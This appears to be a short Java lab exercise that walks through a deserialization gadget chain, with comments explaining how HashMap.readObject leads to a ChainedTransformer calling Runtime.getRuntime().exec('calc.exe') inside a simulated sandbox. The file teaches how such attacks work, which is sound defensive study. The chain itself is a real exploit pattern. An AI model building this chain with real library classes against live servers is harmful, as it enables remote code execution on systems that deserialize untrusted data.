import java.util.HashMap;
import visual.VisualDeserialization;
import visual.VisualDeserialization.*;

public class Playground {
    public static void main(String[] args) {
        VisualDeserialization lab = VisualDeserialization.lab();

        // The attacker cannot send code. They send DATA: a graph of objects whose
        // classes already sit on the server's classpath ("gadgets"), wired so
        // that methods the JDK calls anyway lead, one by one, to a dangerous call.
        //
        //   HashMap.readObject()  -> key.hashCode()        (JDK, must re-hash keys)
        //   LookupKey.hashCode()  -> factory.transform()   (a library "cache key")
        //   ChainedTransformer    -> each link in turn
        //   ConstantTransformer   -> "java.lang.Runtime"
        //   InvokerTransformer    -> .getRuntime()  then .exec("calc.exe")
        Transformer chain = new ChainedTransformer(
                new ConstantTransformer("java.lang.Runtime"),
                new InvokerTransformer("getRuntime"),
                new InvokerTransformer("exec", "calc.exe"));

        HashMap<Object, Object> payload = new HashMap<>();
        // (ysoserial builds this with a harmless transformer and swaps the real
        // one in by reflection, so put() does not fire on the attacker's machine.
        // Here the sink is simulated, so a plain put() is fine.)
        payload.put(new LookupKey(chain, "any"), "value");

        byte[] bytes = lab.serialize(payload);

        // The server reads it with no filter. Nobody calls hashCode() on purpose:
        // HashMap.readObject() does, because that is how a HashMap is rebuilt.
        lab.readAs(bytes, HashMap.class);
        lab.report();
    }
}
